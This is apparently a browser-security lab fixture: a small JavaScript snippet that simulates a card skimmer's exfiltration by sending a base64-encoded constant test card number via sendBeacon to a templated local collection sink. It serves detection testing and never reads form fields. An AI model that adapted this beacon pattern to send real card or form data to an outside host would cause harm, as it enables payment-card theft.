// Blink lab: canary_beacon_base64 scenario.
// LAB FIXTURE - inert by design: sends a constant test card number chosen by the test harness
// (a lab query parameter, Luhn-valid in the 411111 test range), base64-encoded, to the
// localhost lab sink. It never reads a form field.
(function () {
  "use strict";
  var CONSTANT_TEST_VALUE = "${constant}";
  navigator.sendBeacon("${sink}/collect", JSON.stringify({ d: btoa(CONSTANT_TEST_VALUE) }));
})();
